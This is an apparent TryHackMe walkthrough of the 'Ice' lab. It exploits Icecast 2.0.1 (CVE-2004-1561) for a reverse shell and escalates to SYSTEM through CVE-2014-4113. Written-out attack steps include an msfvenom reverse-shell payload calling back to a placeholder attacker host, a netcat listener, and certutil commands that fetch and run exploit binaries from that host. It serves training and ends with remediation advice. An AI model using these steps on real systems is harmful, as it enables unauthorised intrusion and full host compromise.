# Ice — TryHackMe Walkthrough

A walkthrough of the **Ice** room on TryHackMe, covering Windows network reconnaissance, identification of an exposed Icecast service, exploitation of **Icecast 2.0.1** using the Win32 remote-code-execution vulnerability **CVE-2004-1561**, and local privilege escalation through the Windows kernel vulnerability **CVE-2014-4113 (MS14-058)**.

The initial Nmap scan identifies a Windows 7 Professional SP1 host and several Windows services, including an Icecast service on port `8000`. The report references Exploit-DB 568 and a GitHub proof of concept for CVE-2004-1561. It adapts the exploit's shellcode using a generated Windows reverse-shell payload, compiles the modified C source, and runs the exploit while listening for a callback on port `443`. The resulting shell runs in the Icecast service context (`dark-pc\dark`).

For privilege escalation, the report uses WinPEAS to identify a potential kernel vulnerability, CVE-2014-4113. It then transfers the relevant Windows exploit binary to the target and executes it. The final evidence shows the resulting process running as `NT AUTHORITY\SYSTEM`.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, callback addresses, exploit binaries, and flags are lab-specific. Do not reuse payloads against third-party systems.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Ice |
| Difficulty | Easy |
| Operating System | Windows 7 Professional SP1 (Build 7601) |
| Machine Type | Windows Boot2Root |
| Primary Services | SMB/NetBIOS, RDP, HTTP, Icecast |
| Icecast Service | Icecast 2.0.1 |
| Icecast Port | 8000 |
| Initial Vulnerability | Icecast Win32 remote code execution |
| Initial CVE | CVE-2004-1561 |
| Exploit Reference | Exploit-DB 568 |
| Initial Access | Reverse shell through Icecast |
| Initial User Context | `dark-pc\dark` |
| Privilege Escalation | Windows kernel local privilege escalation |
| Privilege Escalation CVE | CVE-2014-4113 (MS14-058) |
| Final Access | `NT AUTHORITY\SYSTEM` |

## Scope

The assessment covers the exposed Windows network services, Icecast service identification and version assessment, exploitation of the Icecast 2.0.1 remote-code-execution vulnerability, reverse-shell access, Windows local privilege enumeration with WinPEAS, and privilege escalation through CVE-2014-4113. The supplied report contains eight screenshots; all eight are embedded below in their original document order.

## Objectives

- Enumerate exposed TCP ports and identify service versions.
- Identify the Icecast service and version on port `8000`.
- Research CVE-2004-1561 and the available proof-of-concept code.
- Generate a Windows reverse-shell payload for the authorized lab.
- Replace the shellcode in the C exploit source.
- Compile the modified exploit.
- Start a Netcat listener and execute the Icecast exploit.
- Verify the initial Windows shell and user context.
- Transfer and run WinPEAS for local privilege enumeration.
- Identify the CVE-2014-4113 privilege-escalation opportunity.
- Transfer and execute the corresponding Windows exploit.
- Verify SYSTEM-level access.

## Skills & Tools

`Nmap` · `Windows Enumeration` · `Icecast` · `CVE-2004-1561` · `Exploit-DB` · `C` · `GCC` · `msfvenom` · `Netcat` · `Reverse Shell` · `WinPEAS` · `Windows Kernel Exploitation` · `CVE-2014-4113` · `MS14-058` · `Certutil`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Identify Windows 7 Professional SP1
        |
        v
Discover Icecast service on port 8000
        |
        v
Identify Icecast 2.0.1
        |
        v
Research CVE-2004-1561 / Exploit-DB 568
        |
        v
Generate Windows reverse-shell shellcode
        |
        v
Replace shellcode in C proof of concept
        |
        v
Compile modified exploit
        |
        v
Start Netcat listener on callback port
        |
        v
Exploit Icecast service
        |
        v
Initial shell as dark-pc\dark
        |
        v
Run WinPEAS
        |
        v
Identify CVE-2014-4113 (MS14-058)
        |
        v
Transfer and execute kernel exploit
        |
        v
Verify NT AUTHORITY\SYSTEM
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies a Windows 7 Professional SP1 host (Build 7601). The scan shows Windows networking services and an Icecast service exposed on port `8000`.

| Port | Service | Observation |
|---|---|---|
| 80 | HTTP | Microsoft HTTPAPI / Windows web service |
| 135 | MSRPC | Microsoft Windows RPC |
| 139 | NetBIOS-SSN | Windows file and printer sharing |
| 445 | SMB | Microsoft Windows networking |
| 3389 | RDP | Remote Desktop |
| 8000 | HTTP / Icecast | Icecast streaming service; primary attack surface |
| 4915x–4916x | MSRPC | Additional Windows RPC endpoints |

The Icecast service is the key finding because the identified version is associated with a historical remote-code-execution vulnerability.

![Ice walkthrough evidence 01](assets/ice-stage-01.png)

### 2. Identify and Research the Icecast Vulnerability

The report references two sources for the Icecast vulnerability:

- [Exploit-DB 568 — Icecast Win32 Remote Code Execution](https://www.exploit-db.com/exploits/568)
- [CVE-2004-1561 proof of concept — GitHub](https://github.com/ivanitlearning/CVE-2004-1561/tree/master)

The issue affects Icecast versions up to and including `2.0.1` and is identified as **CVE-2004-1561**. The report uses the C proof of concept and modifies its shellcode so the exploit can connect back to the attacking machine.

The original source must be reviewed and adjusted for the current lab target and callback configuration before compilation.

### 3. Generate the Windows Payload

The report generates Windows reverse-shell shellcode with `msfvenom`. The callback address and port must be reachable from the target and must match the listener used later.

A generalized example is:

```bash
msfvenom -p windows/shell_reverse_tcp \
  LHOST=<ATTACKER_IP> LPORT=<CALLBACK_PORT> \
  -f c -a x86 --platform windows
```

The generated C-formatted shellcode is then used to replace the original shellcode buffer in the proof-of-concept source.

The screenshot shows the generated payload and its C representation. Keep the callback details specific to the authorized lab environment.

![Ice walkthrough evidence 02](assets/ice-stage-02.png)

### 4. Replace the Shellcode in the C Exploit

The report edits the C proof of concept and replaces the original shellcode with the generated payload. It also checks that the target address and relevant exploit settings are appropriate for the lab instance.

The screenshot shows the source file after the shellcode replacement. This is the modified exploit that will be compiled and executed in the next stage.

![Ice walkthrough evidence 03](assets/ice-stage-03.png)

### 5. Compile the Modified Exploit

Compile the modified C source using GCC:

```bash
gcc 568-edit.c -o 568
```

Verify that the executable was created:

```bash
ls -la
```

The report shows the compilation and resulting executable in the working directory.

![Ice walkthrough evidence 04](assets/ice-stage-04.png)

### 6. Start a Netcat Listener

Start a listener using the same callback port configured in the generated shellcode. The report uses port `443`:

```bash
sudo nc -nvlp 443
```

Keep the listener running while executing the exploit.

![Ice walkthrough evidence 05](assets/ice-stage-05.png)

### 7. Execute the Icecast Exploit

Run the compiled exploit against the target:

```bash
./568 <TARGET_IP>
```

The report's exploit output identifies the Icecast target, sends the malformed request, and reports that the server is vulnerable. The exploit should be run only against the assigned TryHackMe machine.

![Ice walkthrough evidence 06](assets/ice-stage-06.png)

### 8. Confirm the Initial Shell

When exploitation succeeds, the Netcat listener receives a connection from the target. Verify the current user:

```cmd
whoami
```

The report confirms the initial shell context:

```text
dark-pc\dark
```

This establishes command execution through the vulnerable Icecast service. The initial account is not SYSTEM, so local enumeration is required to identify a privilege-escalation path.

![Ice walkthrough evidence 07](assets/ice-stage-07.png)

## Windows Privilege Escalation

### 9. Enumerate the Host with WinPEAS

The report transfers WinPEAS to the Windows host using Certutil and runs it to identify local privilege-escalation opportunities.

A typical lab transfer workflow is:

```bash
python3 -m http.server 80
```

From the Windows shell:

```cmd
certutil.exe -urlcache -split -f http://<ATTACKER_IP>/winPEAS.exe winPEAS.exe
```

Run the enumeration tool from a writable directory:

```cmd
winPEAS.exe
```

The report states that WinPEAS identifies the host as potentially vulnerable to **CVE-2014-4113**. The supplied document does not include a separate WinPEAS screenshot, so this finding is described from the report text.

### 10. Research CVE-2014-4113 (MS14-058)

The report references a Windows kernel exploit associated with CVE-2014-4113:

[Windows kernel exploit — CVE-2014-4113 / MS14-058](https://github.com/SecWiki/windows-kernel-exploits/blob/master/MS14-058/CVE-2014-4113-Exploit.rar)

CVE-2014-4113 is a Windows Win32k privilege-escalation vulnerability addressed by Microsoft Security Bulletin MS14-058. The report uses the corresponding lab exploit to elevate the initial user context.

Confirm the operating-system build and exploit compatibility before testing. Kernel exploits can destabilize or crash a host if the target is not a supported configuration.

### 11. Transfer the Privilege-Escalation Executable

The report starts a Python HTTP server on the attacking machine and downloads the Windows exploit executable to the target with Certutil.

The screenshot shows the transfer of `Win64.exe`:

```cmd
certutil.exe -urlcache -split -f http://<ATTACKER_IP>/Win64.exe Win64.exe
```

Verify that the file is present:

```cmd
dir
```

![Ice walkthrough evidence 08](assets/ice-stage-08.png)

### 12. Execute the Exploit and Verify SYSTEM Access

The report executes the transferred binary and checks the resulting security context:

```cmd
Win64.exe
whoami
```

The final screenshot shows:

```text
nt authority\system
```

This confirms that the privilege-escalation stage succeeded and that the process obtained SYSTEM-level privileges.

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Icecast 2.0.1 exposed on port 8000 | High | Exposes a legacy streaming service to network-based attacks |
| Icecast remote code execution (CVE-2004-1561) | Critical | Allows remote command execution on the Windows host |
| Initial shell obtained as `dark-pc\dark` | High | Provides an authenticated foothold on the target |
| Windows kernel privilege-escalation vulnerability (CVE-2014-4113) | Critical | Can allow a local user to elevate privileges |
| SYSTEM-level execution achieved | Critical | Demonstrates full compromise of the Windows host |

## Remediation Recommendations

- Upgrade Icecast to a supported version that is not affected by CVE-2004-1561.
- Remove legacy streaming services that are no longer required.
- Restrict access to Icecast management and streaming ports to trusted networks.
- Inventory exposed services and continuously monitor for unsupported versions.
- Apply Microsoft security updates addressing CVE-2014-4113 / MS14-058.
- Upgrade unsupported Windows operating systems to a currently supported release.
- Run application services under dedicated, least-privileged service accounts.
- Restrict outbound connections from servers to reduce reverse-shell opportunities.
- Monitor unusual service crashes, malformed requests, and unexpected child processes.
- Use endpoint detection and response to identify suspicious binaries and privilege-escalation behavior.
- Validate local privilege boundaries and remove unnecessary local administrative rights.
- Rotate credentials and investigate persistence after any confirmed SYSTEM-level compromise.

## References

- [TryHackMe — Ice](https://tryhackme.com/room/ice)
- [Exploit-DB 568 — Icecast Win32 Remote Code Execution](https://www.exploit-db.com/exploits/568)
- [CVE-2004-1561 Proof of Concept](https://github.com/ivanitlearning/CVE-2004-1561/tree/master)
- [CVE-2014-4113 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2014-4113)
- [Microsoft Security Bulletin MS14-058](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2014/ms14-058)
- [Windows Kernel Exploits — SecWiki](https://github.com/SecWiki/windows-kernel-exploits)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Metasploit Framework](https://github.com/rapid7/metasploit-framework)
- [WinPEAS — PEASS-ng](https://github.com/peass-ng/PEASS-ng)

---

*All 8 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap service scan, generated Windows shellcode, modified C exploit source, GCC compilation and executable listing, Netcat listener, Icecast exploit execution, initial reverse shell as `dark-pc\dark`, and Certutil transfer plus final SYSTEM identity verification. The report mentions WinPEAS output and the CVE-2014-4113 finding, but does not include a separate screenshot of that output. Commands use placeholders for target and callback addresses.*
